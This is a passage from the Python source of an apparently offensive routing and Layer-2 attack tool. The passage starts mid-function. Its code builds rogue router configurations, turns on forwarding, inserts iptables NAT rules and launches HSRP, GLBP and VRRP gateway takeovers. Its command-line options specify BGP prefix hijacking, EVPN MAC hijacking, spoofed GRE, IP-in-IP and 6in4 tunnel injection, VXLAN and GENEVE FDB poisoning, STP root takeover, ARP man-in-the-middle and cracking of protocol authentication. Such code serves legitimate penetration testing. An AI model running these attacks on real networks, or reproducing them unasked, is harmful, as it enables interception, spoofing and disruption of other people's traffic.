                        writer.write(ospfd_peer_config)
                        writer.close()
                        writer = open('{}/{}_peer_staticd.conf'.format(user_var.path, v_packet.source_ip), 'w')
                        writer.write(staticd_peer_config)
                        writer.close()

                        zebrad_config = ospf.build_peer_zebra_configuration()
                        writer = open('{}/{}_zebra.conf'.format(user_var.path, v_packet.source_ip), 'w')
                        writer.write(zebrad_config)
                        writer.close()

                    print(Fore.CYAN + Style.BRIGHT + '[+]Created OSPF configurations for {} in {}'.format(v_packet.source_ip, user_var.path))
                    

                for v_packet in vulnerable_rip_packets:
                    # FIXME look into getting this done in a better way
                    rip_config, staticd_config, pbrd_config = rip.build_configurations(v_packet)
                    writer = open('{}/{}_ripd.conf'.format(user_var.path, v_packet.source_ip), 'w')
                    writer.write(rip_config)
                    writer.close()
                    writer = open('{}/{}_staticd.conf'.format(user_var.path, v_packet.source_ip), 'w')
                    writer.write(staticd_config)
                    writer.close()
                    writer = open('{}/{}_pbrd.conf'.format(user_var.path, v_packet.source_ip), 'w')
                    writer.write(pbrd_config)
                    writer.close()

                                        # FIXME
                    # Code for demo, to come back to this and give it a proper cleaning
                    if user_var.redirect_local or user_var.inject_local:
                        ripd_peer_config, staticd_peer_config = rip.build_peer_configuration(v_packet)
                        writer = open('{}/{}_peer_ripd.conf'.format(user_var.path, v_packet.source_ip), 'w')
                        writer.write(ripd_peer_config)
                        writer.close()
                        writer = open('{}/{}_peer_staticd.conf'.format(user_var.path, v_packet.source_ip), 'w')
                        writer.write(staticd_peer_config)
                        writer.close()
                        zebrad_config = rip.build_peer_zebra_configuration()
                        writer = open('{}/{}_zebra.conf'.format(user_var.path, v_packet.source_ip), 'w')
                        writer.write(zebrad_config)
                        writer.close()
                    
                    print(Fore.CYAN + Style.BRIGHT + '[+]Created RIP configurations for {} in {}'.format(v_packet.source_ip, user_var.path))

                for v_packet in vulnerable_bgp_packets:
                    bgpd_config, staticd_config, pbrd_config = bgp.build_configurations(v_packet)
                    writer = open('{}/{}_bgpd.conf'.format(user_var.path, v_packet.source_ip), 'w')
                    writer.write(bgpd_config)
                    writer.close()
                    writer = open('{}/{}_staticd.conf'.format(user_var.path, v_packet.source_ip), 'w')
                    writer.write(staticd_config)
                    writer.close()
                    writer = open('{}/{}_pbrd.conf'.format(user_var.path, v_packet.source_ip), 'w')
                    writer.write(pbrd_config)
                    writer.close()

                    print(Fore.CYAN + Style.BRIGHT + '[+]Created BGP configurations for {} in {}'.format(v_packet.source_ip, user_var.path))

                for v_packet in vulnerable_isis_packets:
                    isisd_config, staticd_config, pbrd_config = isis.build_configurations(v_packet)
                    writer = open('{}/{}_isisd.conf'.format(user_var.path, v_packet.source_ip), 'w')
                    writer.write(isisd_config)
                    writer.close()
                    writer = open('{}/{}_staticd.conf'.format(user_var.path, v_packet.source_ip), 'w')
                    writer.write(staticd_config)
                    writer.close()
                    writer = open('{}/{}_pbrd.conf'.format(user_var.path, v_packet.source_ip), 'w')
                    writer.write(pbrd_config)
                    writer.close()

                    print(Fore.CYAN + Style.BRIGHT + '[+]Created IS-IS configurations for {} in {}'.format(v_packet.source_ip, user_var.path))

                # FIXME these user_var things

                if user_var.attack:
                    print(Fore.YELLOW + Style.BRIGHT + "[-]Performing an attack.")

                    # Intercepted traffic is forwarded on to its real
                    # destination by the host kernel, so forwarding must be on.
                    utility.set_ipv4_forwarding(True)

                    cidr, gateway = utility.getMainTableIPV4Routes()
                    # routing_table.set_network_with_cidr(cidr)
                    # routing_table.set_gateways(gateway)

                    pickle.dump(cidr, open('{}/cidr.p'.format(user_var.path), 'wb'))
                    pickle.dump(gateway, open('{}/gws.p'.format(user_var.path), 'wb'))

                    docker_wrapper.stop_and_remove_containers()
                    if user_var.redirect_local or user_var.inject_local:
                        docker_wrapper.build_and_run_peer_container()
                    docker_wrapper.build_and_run_container()
                    if user_var.redirect:
                        utility.iptablesFILTER("insert", user_var)
                        utility.iptablesDNAT("insert", user_var)
                        utility.iptablesSNAT("insert", user_var)
                    elif user_var.redirect_local:
                        utility.iptablesFILTER("insert", user_var)
                        utility.iptablesDNAT("insert", user_var)
                        utility.iptablesSNAT("insert", user_var)
                    else:
                        utility.iptablesFILTER("insert", user_var)
                        utility.iptablesSNAT("insert", user_var)

                    # Only DRP attacks peer a weaponised router into the domain,
                    # so the "reachable" snapshot is taken here. FHRP takeovers
                    # (HSRP/GLBP/VRRP) learn no routes and intentionally skip it.
                    if visibility is not None:
                        print(Fore.YELLOW + Style.BRIGHT + '[-]Waiting for the weaponised router to converge before snapshotting reachability...')
                        _finalise_report_attack_state(visibility)

            if 'hsrp' in user_var.protocol and user_var.attack:

                # FIXME run the HSRP attack
                # FIXME we need to keep track of the default gateways
                # FIXME possible look at the active one and set our default gw to that
                # FIXME then do clean up
                # FIXME what if there is another gateway????
                print(Fore.YELLOW + Style.BRIGHT + '[-]Performing an HSRP attack')
                hsrp.hsrp_attack_start(user_var.attack_count)
                print(Fore.YELLOW + Style.BRIGHT + '[-]Finished HSRP attack')

            if 'glbp' in user_var.protocol and user_var.attack:
                print(Fore.YELLOW + Style.BRIGHT + '[-]Performing a GLBP attack')
                glbp.glbp_attack_start(user_var.attack_count)
                print(Fore.YELLOW + Style.BRIGHT + '[-]Finished GLBP attack')

            if 'vrrp' in user_var.protocol and user_var.attack:
                vrrp_config = None
                vulnerable_vrrp_packet = None
                for v_packet in vulnerable_vrrp_packets:
                    vrrp_config = vrrp.build_configuration(v_packet)
                    vulnerable_vrrp_packet = v_packet

                    if not create_config_path():
                        return
                
                    writer = open('{}/{}_keepalived.conf'.format(user_var.path, v_packet.source_ip), 'w')
                    writer.write(vrrp_config)
                    writer.close()
                    print('Created VRRP configuration for {} in {}'.format(v_packet.source_ip, user_var.path))

                if user_var.attack:
                    print(Fore.YELLOW + Style.BRIGHT + '[+]Performing an attack')

                    docker_wrapper.stop_and_remove_containers()
                    docker_wrapper.build_and_run_container_vrrp()

        if visibility is not None:
            report.write_report(visibility, user_var.report)
            print(Fore.GREEN + Style.BRIGHT + '[+]Wrote network-visibility report to {}'.format(user_var.report))


def create_config_path():
    if not os.path.exists(user_var.path):
        print(Fore.YELLOW + Style.BRIGHT + "[-]Provided path does not exist.")
        try:
            os.mkdir(user_var.path)
        except OSError:
            print("Creation of the path {} failed. Could not create configuration files.".format(user_var.path))
            return False
    return True

def cli():

    ascii_art = '''\n
  MMMMMMMMMMMMMMMNmdhhhhdmNMMMMMMMMMMMMMMM
  MMMMMMMMMMNho:.          `:+hNMMMMMMMMMM
  MMMMMMMMy:`                   :yNMMMMMMM
  MMMMMMs.           .+/:`        `oNMMMMM
  MMMMd.         `   +dhs+          .hMMMM
  MMMy         -hhy.  /dyy`           oMMM
  MMh          `hdho   +dy/  `/:       sMM
  MN`           `ddy/  :dhs` yhy-       mM
  My             hdy/ /ddh: .ddy+       +M
  M/       .`    dhy:odhy- /hdh: .:`    -M
  M/      :yh/  /dhhhdhy-/hdh+` :dh.    .M
  M:     -ood`..ddhyssyyyhhh-.:+ddy:    .M
  M:    `hhhs.`hdhhhhyyssssyhdhhy/.     .M
  M/     +hd++shhddhhdddhysshy/`        -M
  M/     -hhyyyyyyhdhhyyhhsy:           :M
  M/       `ohhhhyyhhdhyyyy/            .M
  M/        `+hdhhhhhhddhyy             .M
  M/          .:/dddmmdmmd.             .M
  M/            ,sddmmddyo              .M
  MhssssssssssssymmmmNmmmddsssssssssssssyM
'''

    parser = argparse.ArgumentParser(usage=ascii_art)

    parser.add_argument('--interface', required=False, help='Specify the interface from which the attack will be performed. Required for scan/attack and for live --crack; optional when --crack reads a --pcap.')
    parser.add_argument('--count', required=False, help='Number of packets to capture during a scan (default 1, or unlimited when --scan-timeout is set).', default=None)
    parser.add_argument('--scan-timeout', required=False, type=int, default=None, help='Stop the scan after this many seconds even if --count packets have not arrived. Recommended for quiet protocols like BGP, e.g. --scan-timeout 20.')
    parser.add_argument('--attack-count', required=False, help='Specify the duration of a HSRP attack in number of packets to capture.', default=100)
    parser.add_argument('--inject', required=False, action='append', help='Specify an IP address to route. Example: 10.20.30.4/24 or 1.1.1.1/32',  nargs='+')
    parser.add_argument('--hijack', required=False, action='append', nargs='+', help='BGP: hijack traffic for a target prefix by advertising its more-specific(s). For a block (e.g. a pod CIDR 10.244.0.0/16 or a LoadBalancer pool 192.0.2.0/24) Routopsy injects the covering more-specifics, which always win longest-prefix match. For a /32 host route it advertises the equal prefix (relies on BGP best-path). Implies --scan --attack.')
    # FIXME
    # fix the redirect flag description
    parser.add_argument('--redirect', required=False, action='append', help='Redirect this traffic to me', nargs='+')
    parser.add_argument('--inject-local', required=False, action='append', help='Specify an IP address to route. Example: 10.20.30.4/24 or 1.1.1.1/32',  nargs='+')
    parser.add_argument('--redirect-local', required=False, action='append', help='Specify an IP address to route. Example: 10.20.30.4/24 or 1.1.1.1/32',  nargs='+')
    parser.add_argument('--clean', required=False, action='store_true', help='Clean container, iptables and blackhole routes')
    parser.add_argument('--target', required=False, help='Specify which device with a vulnerable configuration to attack.')
    parser.add_argument('--scan', required=False, action='store_true', help='Specify whether to perform a scan.')
    parser.add_argument('--attack', required=False, action='store_true', help='Specify whether to perform an attack.')
    parser.add_argument('--protocol', required=False, nargs='*', choices=utility.protocols, help="Specify the protocol.")
    parser.add_argument('--asn', required=False, type=int, default=None, help='BGP only: local ASN for the weaponised router. Default is the victim\'s observed ASN (iBGP). Set it to the ASN the victim expects from this peer to target an eBGP session.')
    parser.add_argument('--password', required=False, help='Specify the password to setup crypto auth between the protocols.')
    parser.add_argument('--path', required=False, help='Specify the location where config files are stored and read from.', default='/tmp/config')
    parser.add_argument('--crack', required=False, action='store_true', help='Offline-crack captured protocol authentication against a wordlist. Capture live on --interface, or read a --pcap.')
    parser.add_argument('--wordlist', required=False, help='Wordlist file to use with --crack. Optional if only --john is given.')
    parser.add_argument('--pcap', required=False, help='Read packets from this pcap for --crack instead of capturing live.')
    parser.add_argument('--john', required=False, help='Also write captured auth hashes to this file as John the Ripper lines (net-md5/tcp-md5/hsrp/eigrp) for offline GPU cracking.')
    parser.add_argument('--report', required=False, help='Write a self-contained HTML network-visibility report to this file (accessible vs reachable vs post-attack networks).')
    parser.add_argument('--vxlan-scan', required=False, metavar='VTEP_IP', help='VXLAN recon (self-contained): enumerate which VNIs a target VTEP serves by sweeping it with encapsulated ARP probes. Needs --interface. Pair with --vxlan-overlay for the best chance of leaking overlay hosts.')
    parser.add_argument('--vxlan-overlay', required=False, metavar='CIDR', help='Overlay subnet expected behind the VTEP (e.g. 10.123.123.0/24); Routopsy ARPs for likely hosts in it to confirm VNIs and leak overlay IP/MACs.')
    parser.add_argument('--vxlan-vni', required=False, default='1-100', metavar='RANGE', help='VNI range to sweep for --vxlan-scan. Comma/range syntax, e.g. "5000" or "1-100,9000-9003". Default 1-100.')
    parser.add_argument('--vxlan-port', required=False, metavar='PORT', help='UDP port(s) to probe for --vxlan-scan (comma-separated). Default probes both 4789 and 8472. For --vxlan-inject a single port is used (default 4789).')
    parser.add_argument('--vxlan-inject', required=False, metavar='VTEP_IP', help='VXLAN overlay injection (self-contained): once a VNI is known, inject frames onto the overlay. Proves an L3 foothold (ICMP echo), and with --vxlan-poison/--vxlan-listen poisons the victim FDB and captures flooded traffic. Needs --interface and a single --vxlan-vni.')
    parser.add_argument('--vxlan-reach', required=False, metavar='IP', help='Overlay IP to ICMP-echo through the VTEP for --vxlan-inject (defaults to the first host of --vxlan-overlay, typically the gateway/SVI).')
    parser.add_argument('--vxlan-poison', required=False, metavar='MAC', help='Poison the victim VTEP FDB for --vxlan-inject: announce this inner MAC as ours so overlay traffic for it floods to us. Use a victim host MAC, or ff:ff:ff:ff:ff:ff for broadcast/unknown-unicast.')
    parser.add_argument('--vxlan-listen', required=False, type=int, metavar='SECONDS', help='After injecting/poisoning, passively capture overlay frames flooded to us for this many seconds.')
    parser.add_argument('--vxlan-connect', required=False, metavar='VTEP_IP', help='VXLAN routing follow-through (Phase 3): create a kernel VXLAN netdev joined to the victim VNI (remote = this VTEP), giving the host a real interface on the overlay so the normal --scan/--attack engine can peer OSPF/BGP over it. Needs --interface (underlay dev), a single --vxlan-vni, and root. Bare metal only. Pair with --vxlan-local-ip; remove with --vxlan-disconnect.')
    parser.add_argument('--vxlan-local-ip', required=False, metavar='CIDR', help='Overlay IP to assign to the kernel VTEP for --vxlan-connect, e.g. 10.123.123.66/24.')
    parser.add_argument('--vxlan-disconnect', required=False, action='store_true', help='Tear down the kernel VTEP created by --vxlan-connect (uses --vxlan-vni to derive the interface name).')
    parser.add_argument('--geneve-scan', required=False, metavar='ENDPOINT_IP', help='GENEVE recon (self-contained): enumerate which VNIs a target endpoint serves (udp/6081) by sweeping it with encapsulated ARP probes. Same VU#199397 decapsulate-and-route flaw as VXLAN/GRE; also the fabric behind AWS Gateway Load Balancer appliance insertion. Needs --interface. Pair with --geneve-overlay for the best chance of leaking overlay hosts.')
    parser.add_argument('--geneve-overlay', required=False, metavar='CIDR', help='Overlay subnet expected behind the GENEVE endpoint (e.g. 10.123.123.0/24); Routopsy ARPs for likely hosts in it to confirm VNIs and leak overlay IP/MACs.')
    parser.add_argument('--geneve-vni', required=False, default='1-100', metavar='RANGE', help='VNI range to sweep for --geneve-scan. Comma/range syntax, e.g. "5000" or "1-100,9000-9003". Default 1-100.')
    parser.add_argument('--geneve-port', required=False, metavar='PORT', help='UDP port(s) to probe for --geneve-scan (comma-separated). Default 6081. For --geneve-inject/--geneve-connect a single port is used (default 6081).')
    parser.add_argument('--geneve-inject', required=False, metavar='ENDPOINT_IP', help='GENEVE overlay injection (self-contained): once a VNI is known, inject frames onto the overlay. Proves an L3 foothold (ICMP echo), and with --geneve-poison/--geneve-listen poisons the victim FDB and captures flooded traffic. Needs --interface and a single --geneve-vni.')
    parser.add_argument('--geneve-reach', required=False, metavar='IP', help='Overlay IP to ICMP-echo through the endpoint for --geneve-inject (defaults to the first host of --geneve-overlay, typically the gateway/SVI).')
    parser.add_argument('--geneve-poison', required=False, metavar='MAC', help='Poison the victim endpoint FDB for --geneve-inject: announce this inner MAC as ours so overlay traffic for it floods to us. Use a victim host MAC, or ff:ff:ff:ff:ff:ff for broadcast/unknown-unicast.')
    parser.add_argument('--geneve-listen', required=False, type=int, metavar='SECONDS', help='After injecting/poisoning, passively capture overlay frames flooded to us for this many seconds.')
    parser.add_argument('--geneve-connect', required=False, metavar='ENDPOINT_IP', help='GENEVE routing follow-through (Phase 3): create a kernel GENEVE netdev joined to the victim VNI (remote = this endpoint), giving the host a real interface on the overlay so the normal --scan/--attack engine can peer OSPF/BGP over it. Needs a single --geneve-vni and root. Bare metal only. Pair with --geneve-local-ip; remove with --geneve-disconnect.')
    parser.add_argument('--geneve-local-ip', required=False, metavar='CIDR', help='Overlay IP to assign to the kernel GENEVE netdev for --geneve-connect, e.g. 10.123.123.66/24.')
    parser.add_argument('--geneve-disconnect', required=False, action='store_true', help='Tear down the kernel GENEVE netdev created by --geneve-connect (uses --geneve-vni to derive the interface name).')
    parser.add_argument('--evpn-scan', required=False, metavar='PEER_IP', help='EVPN control-plane recon (self-contained): peer a VXLAN fabric\'s BGP EVPN (RFC 7432) receive-only and map the overlay. Type-2 (MAC/IP) routes reveal each host MAC/IP, its VNI and the VTEP behind it; Type-3 (IMET) routes enumerate the VTEPs. Point it at a route-reflector or a leaf that will peer you (TCP/179). Needs --evpn-asn; advertises nothing. The recon a Type-2 MAC hijack builds on.')
    parser.add_argument('--evpn-asn', required=False, type=int, metavar='ASN', help='Local AS to present in the EVPN session for --evpn-scan / --evpn-hijack. For an iBGP fabric this must match the fabric AS (the peer rejects a mismatched remote-as).')
    parser.add_argument('--evpn-local-ip', required=False, metavar='IP', help='Source address to bind the EVPN session for --evpn-scan / --evpn-hijack (and default BGP router-id). Must be an address the peer will accept the session from.')
    parser.add_argument('--evpn-router-id', required=False, metavar='IP', help='BGP router-id for --evpn-scan / --evpn-hijack (defaults to --evpn-local-ip).')
    parser.add_argument('--evpn-hijack', required=False, metavar='PEER_IP', help='EVPN Type-2 MAC hijack: peer a VXLAN fabric\'s BGP EVPN (an RR or an accepting leaf, TCP/179) and originate a Type-2 (MAC/IP) route claiming --evpn-victim-mac lives behind --evpn-vtep on --evpn-vni. Carries the VNI\'s auto Route Target, the VXLAN encap community and a MAC-mobility sequence that out-ranks the genuine route, so every VTEP re-installs victim-MAC -> attacker and unicast for it tunnels to you. Needs --evpn-asn, --evpn-victim-mac, --evpn-vtep, --evpn-vni. Holds the session (--evpn-hold-time) to keep the route; dropping it withdraws the lie.')
    parser.add_argument('--evpn-victim-mac', required=False, metavar='MAC', help='Victim MAC to hijack for --evpn-hijack (aa:bb:cc:dd:ee:ff). Take it from --evpn-scan output.')
    parser.add_argument('--evpn-vtep', required=False, metavar='IP', help='Attacker VTEP IP advertised as the next-hop for --evpn-hijack: where leaves will tunnel the hijacked MAC\'s traffic. Must be reachable in the fabric underlay.')
    parser.add_argument('--evpn-vni', required=False, type=int, metavar='VNI', help='VXLAN VNI the victim MAC lives on, for --evpn-hijack (from --evpn-scan).')
    parser.add_argument('--evpn-victim-ip', required=False, metavar='IP', help='Optional host IP to bundle into the hijack Type-2 (MAC/IP) route; omit for a MAC-only route.')
    parser.add_argument('--evpn-rd', required=False, metavar='RD', help='Route Distinguisher for the hijack route (default <router-id>:2). Keep it distinct from the real VTEP\'s RD so both routes coexist and MAC-mobility decides the winner.')
    parser.add_argument('--evpn-mobility-seq', required=False, type=int, default=1, metavar='N', help='MAC-mobility sequence number for --evpn-hijack (default 1). Must exceed the genuine route\'s (0 for a stable host) to win; raise it if the real VTEP fights back.')
    parser.add_argument('--evpn-sticky', required=False, action='store_true', help='Set the MAC-mobility sticky/static bit on the hijack route. This pins the MAC harder, but tends to trip the fabric\'s duplicate-address detection and FREEZE the victim MAC fabric-wide -- a noisier, longer-lasting DoS that does not cleanly revert when you withdraw. Default off: a surgical interception that wins on sequence number while the session holds and cleanly releases when it drops.')
    parser.add_argument('--evpn-no-vtep-announce', required=False, action='store_true', help='Do not also send a Type-3 (IMET) route registering the attacker as a VTEP for --evpn-hijack (sent by default).')
    parser.add_argument('--evpn-hold-time', required=False, type=float, metavar='SECS', help='How long to hold the EVPN session open after injecting the hijack route (default 60s). The route stays installed only while the session is up.')
    parser.add_argument('--gre-scan', required=False, metavar='ENDPOINT_IP', help='GRE recon (self-contained): test whether a GRE tunnel endpoint decapsulates unvalidated GRE and routes the inner packet inward (CVE-2024-7595). Sends a GRE-wrapped ICMP echo whose inner source is ours and watches for the reply to return un-encapsulated. Needs --interface. Pair with --gre-inner-target or --gre-overlay.')
    parser.add_argument('--gre-overlay', required=False, metavar='CIDR', help='Network expected behind the GRE endpoint (e.g. 10.20.20.0/24); Routopsy probes the likely hosts in it (.1/.254) as inner targets for --gre-scan.')
    parser.add_argument('--gre-inner-target', required=False, metavar='IP', help='A single internal IP to probe as the inner destination for --gre-scan (e.g. the endpoint\'s inside interface or a host behind it). Overrides --gre-overlay.')
    parser.add_argument('--gre-inner-src', required=False, metavar='IP', help='Source address for the inner probe (must route back to you); defaults to the --interface IP. The decapsulated reply returns here.')
    parser.add_argument('--gre-outer-src', required=False, metavar='IP', help='Spoof the OUTER tunnel source for --gre-scan/--gre-inject. Endpoints that validate the tunnel source (e.g. RouterOS, which decapsulates only from the configured peer) ignore GRE from anyone else; set this to the configured peer\'s address to defeat that. The inner source still routes the reply back to you, so keep --gre-inner-src reachable. Needs an on-path/same-segment position (or no egress BCP38) for the spoofed source to reach the endpoint.')
    parser.add_argument('--gre-key', required=False, metavar='KEY', help='GRE key(s) to try for --gre-scan (RFC 2890; comma-separated 32-bit ints). Routopsy always tries no-key first, then each key. Not a brute-forcer. For --gre-inject a single key is used.')
    parser.add_argument('--gre-inject', required=False, metavar='ENDPOINT_IP', help='GRE injection (self-contained): once --gre-scan confirms the endpoint decapsulates unvalidated GRE, wrap an ICMP echo in GRE and inject it into the network behind it. Needs --interface and --gre-inner-target. Set --gre-spoof-src to forge a trusted internal source (one-way); pair with --gre-listen to confirm a round-trip foothold.')
    parser.add_argument('--gre-spoof-src', required=False, metavar='IP', help='Forge this inner source address for --gre-inject (spoof a trusted internal host onto the far segment). One-way: replies route to the forged address, not to you. Without it, the inner source defaults to the --interface IP (round-trips).')
    parser.add_argument('--gre-count', required=False, type=int, default=3, metavar='N', help='Number of inner packets to inject for --gre-inject (default 3).')
    parser.add_argument('--gre-listen', required=False, type=float, default=0.0, metavar='SECONDS', help='For --gre-inject: capture replies to the inner source for this many seconds (confirms a live foothold when the source is your own/reachable address).')
    parser.add_argument('--gre-connect', required=False, metavar='ENDPOINT_IP', help='GRE routing follow-through (Phase 3): create a kernel GRE tunnel to the endpoint and steer --gre-route target(s) through it, giving routopsy\'s --scan/--attack engine a real interface into the far network (reachable via the decap). Replies return un-encapsulated, so peer BGP (TCP tolerates it). Needs --interface (underlay dev) and root. Remove with --gre-disconnect.')
    parser.add_argument('--gre-local-ip', required=False, metavar='CIDR', help='Inner/overlay address to assign to the kernel GRE tunnel for --gre-connect, e.g. 10.0.0.66/30 (optional).')
    parser.add_argument('--gre-route', required=False, metavar='CIDR[,CIDR...]', help='Internal destination(s) to route through the --gre-connect tunnel (e.g. an internal BGP peer /32). Comma-separated.')
    parser.add_argument('--gre-disconnect', required=False, action='store_true', help='Tear down the kernel GRE tunnel created by --gre-connect.')
    parser.add_argument('--ipip-scan', required=False, metavar='ENDPOINT_IP', help='IP-in-IP recon (self-contained): test whether an IP-in-IP tunnel endpoint decapsulates unvalidated IP-in-IP and routes the inner packet inward (CVE-2020-10136). Sends an IP-in-IP-wrapped ICMP echo whose inner source is ours and watches for the reply to return un-encapsulated. Same primitive as --gre-scan, with no GRE header or key. Needs --interface. Pair with --ipip-inner-target or --ipip-overlay.')
    parser.add_argument('--ipip-overlay', required=False, metavar='CIDR', help='Network expected behind the IP-in-IP endpoint (e.g. 10.20.20.0/24); Routopsy probes the likely hosts in it (.1/.254) as inner targets for --ipip-scan.')
    parser.add_argument('--ipip-inner-target', required=False, metavar='IP', help='A single internal IP to probe as the inner destination for --ipip-scan (e.g. the endpoint\'s inside interface or a host behind it). Overrides --ipip-overlay.')
    parser.add_argument('--ipip-inner-src', required=False, metavar='IP', help='Source address for the inner probe (must route back to you); defaults to the --interface IP. The decapsulated reply returns here.')
    parser.add_argument('--ipip-outer-src', required=False, metavar='IP', help='Spoof the OUTER tunnel source for --ipip-scan/--ipip-inject. Endpoints that validate the tunnel source (e.g. RouterOS, which decapsulates only from the configured peer) ignore IP-in-IP from anyone else; set this to the configured peer\'s address to defeat that. The inner source still routes the reply back to you, so keep --ipip-inner-src reachable. Needs an on-path/same-segment position (or no egress BCP38) for the spoofed source to reach the endpoint.')
    parser.add_argument('--ipip-inject', required=False, metavar='ENDPOINT_IP', help='IP-in-IP injection (self-contained): once --ipip-scan confirms the endpoint decapsulates unvalidated IP-in-IP, wrap an ICMP echo in an outer IPv4 header and inject it into the network behind it. Needs --interface and --ipip-inner-target. Set --ipip-spoof-src to forge a trusted internal source (one-way); pair with --ipip-listen to confirm a round-trip foothold.')
    parser.add_argument('--ipip-spoof-src', required=False, metavar='IP', help='Forge this inner source address for --ipip-inject (spoof a trusted internal host onto the far segment). One-way: replies route to the forged address, not to you. Without it, the inner source defaults to the --interface IP (round-trips).')
    parser.add_argument('--ipip-count', required=False, type=int, default=3, metavar='N', help='Number of inner packets to inject for --ipip-inject (default 3).')
    parser.add_argument('--ipip-listen', required=False, type=float, default=0.0, metavar='SECONDS', help='For --ipip-inject: capture replies to the inner source for this many seconds (confirms a live foothold when the source is your own/reachable address).')
    parser.add_argument('--ipip-connect', required=False, metavar='ENDPOINT_IP', help='IP-in-IP routing follow-through (Phase 3): create a kernel IP-in-IP tunnel to the endpoint and steer --ipip-route target(s) through it, giving routopsy\'s --scan/--attack engine a real interface into the far network (reachable via the decap). Replies return un-encapsulated, so peer BGP (TCP tolerates it). Needs --interface (underlay dev) and root. Remove with --ipip-disconnect.')
    parser.add_argument('--ipip-local-ip', required=False, metavar='CIDR', help='Inner/overlay address to assign to the kernel IP-in-IP tunnel for --ipip-connect, e.g. 10.0.0.66/30 (optional).')
    parser.add_argument('--ipip-route', required=False, metavar='CIDR[,CIDR...]', help='Internal destination(s) to route through the --ipip-connect tunnel (e.g. an internal BGP peer /32). Comma-separated.')
    parser.add_argument('--ipip-disconnect', required=False, action='store_true', help='Tear down the kernel IP-in-IP tunnel created by --ipip-connect.')
    parser.add_argument('--sit-scan', required=False, metavar='ENDPOINT_IP', help='6in4/SIT recon (self-contained): test whether a 6in4 tunnel endpoint decapsulates unvalidated proto-41 and routes the inner IPv6 packet inward (CVE-2025-23018). Sends a 6in4-wrapped ICMPv6 echo whose inner IPv6 source is ours and watches for the reply to return un-encapsulated. The IPv6-inner sibling of --ipip-scan. Needs --interface and an IPv6 return path. Pair with --sit-inner-target or --sit-overlay.')
    parser.add_argument('--sit-overlay', required=False, metavar='CIDR', help='IPv6 network expected behind the 6in4 endpoint (e.g. 2001:db8:20::/64); Routopsy probes its first host (::1) as the inner target for --sit-scan.')
    parser.add_argument('--sit-inner-target', required=False, metavar='IP6', help='A single internal IPv6 to probe as the inner destination for --sit-scan (e.g. the endpoint\'s inside interface or a host behind it). Overrides --sit-overlay.')
    parser.add_argument('--sit-inner-src', required=False, metavar='IP6', help='IPv6 source for the inner probe (must route back to you); defaults to a global IPv6 on --interface. The decapsulated reply returns here.')
    parser.add_argument('--sit-outer-src', required=False, metavar='IP', help='Spoof the OUTER (IPv4) tunnel source for --sit-scan/--sit-inject. Endpoints that validate the tunnel source (e.g. RouterOS, which decapsulates only from the configured peer) ignore 6in4 from anyone else; set this to the configured peer\'s IPv4 address to defeat that. The inner IPv6 source still routes the reply back to you, so keep --sit-inner-src reachable. Needs an on-path/same-segment position (or no egress BCP38) for the spoofed source to reach the endpoint.')
    parser.add_argument('--sit-inject', required=False, metavar='ENDPOINT_IP', help='6in4/SIT injection (self-contained): once --sit-scan confirms the endpoint decapsulates unvalidated 6in4, wrap an ICMPv6 echo in an outer IPv4 header (proto 41) and inject it into the IPv6 network behind it. Needs --interface and --sit-inner-target. Set --sit-spoof-src to forge a trusted internal IPv6 source (one-way); pair with --sit-listen to confirm a round-trip foothold.')
    parser.add_argument('--sit-spoof-src', required=False, metavar='IP6', help='Forge this inner IPv6 source for --sit-inject (spoof a trusted internal host onto the far segment). One-way: replies route to the forged address, not to you. Without it, the inner source defaults to a global IPv6 on --interface (round-trips).')
    parser.add_argument('--sit-count', required=False, type=int, default=3, metavar='N', help='Number of inner packets to inject for --sit-inject (default 3).')
    parser.add_argument('--sit-listen', required=False, type=float, default=0.0, metavar='SECONDS', help='For --sit-inject: capture replies to the inner IPv6 source for this many seconds (confirms a live foothold when the source is your own/reachable address).')
    parser.add_argument('--sit-connect', required=False, metavar='ENDPOINT_IP', help='6in4 IPv6 routing follow-through: create a kernel 6in4 tunnel to the endpoint and steer --sit-route IPv6 target(s) through it, giving routopsy\'s --scan/--attack engine a real interface into the far IPv6 network (reachable via the decap). The inner route source is pinned to your underlay IPv6 so replies return un-encapsulated — peer IPv6 BGP (TCP tolerates it; OSPFv3 will not). Needs --interface (underlay dev) and root. Remove with --sit-disconnect.')
    parser.add_argument('--sit-local-ip', required=False, metavar='CIDR', help='Inner/overlay IPv6 address to assign to the kernel 6in4 tunnel for --sit-connect, e.g. 2001:db8:ff::66/64 (optional).')
    parser.add_argument('--sit-route', required=False, metavar='CIDR[,CIDR...]', help='Internal IPv6 destination(s) to route through the --sit-connect tunnel (e.g. an internal BGP peer /128). Comma-separated.')
    parser.add_argument('--sit-disconnect', required=False, action='store_true', help='Tear down the kernel 6in4 tunnel created by --sit-connect.')
    parser.add_argument('--lldp-scan', required=False, action='store_true', help='L2 recon (self-contained, passive): listen for LLDP (802.1AB) announcements on --interface and report each neighbour\'s identity, model, port, management address and VLAN membership. LLDP is announce-only (~30s interval), so pair with --scan-timeout (default 35s listen).')
    parser.add_argument('--stp-scan', required=False, action='store_true', help='L2 recon (self-contained, passive): listen for STP/RSTP BPDUs on --interface and report the current root bridge, every transmitting bridge, and whether we could win the root election. Pair with --scan-timeout (default 10s).')
    parser.add_argument('--stp-takeover', required=False, action='store_true', help='L2 attack (self-contained): become the STP root bridge on --interface by emitting superior BPDUs, then verify the segment accepted us. DISRUPTIVE -- reshapes a live L2 topology. Priority via --stp-priority (default 0); hold for --scan-timeout seconds (default 30).')
    parser.add_argument('--stp-priority', required=False, type=int, metavar='N', help='Bridge priority to claim for --stp-takeover (0-65535, lower wins; default 0). Set it just below the observed root to be less aggressive.')
    parser.add_argument('--stp-rstp', required=False, action='store_true', help='For --stp-takeover: emit RSTP (802.1w) BPDUs instead of the default classic 802.1D Configuration BPDUs. The classic default is processed by both kernel Linux bridges and RSTP switches; use this only if a target ignores legacy BPDUs.')
    parser.add_argument('--arp-mitm', required=False, action='store_true', help='L2 attack (self-contained): ARP-poison a victim<->gateway path to become on-path, forward transparently, and feed the intercepted conversation into the network-visibility report (--report). Needs --interface and --arp-victim. Hold for --scan-timeout seconds (default 30); caches are restored on exit.')
    parser.add_argument('--arp-victim', required=False, metavar='IP', help='Victim IP to ARP-poison for --arp-mitm.')
    parser.add_argument('--arp-gateway', required=False, metavar='IP', help='The other endpoint to poison for --arp-mitm (defaults to the host default gateway).')
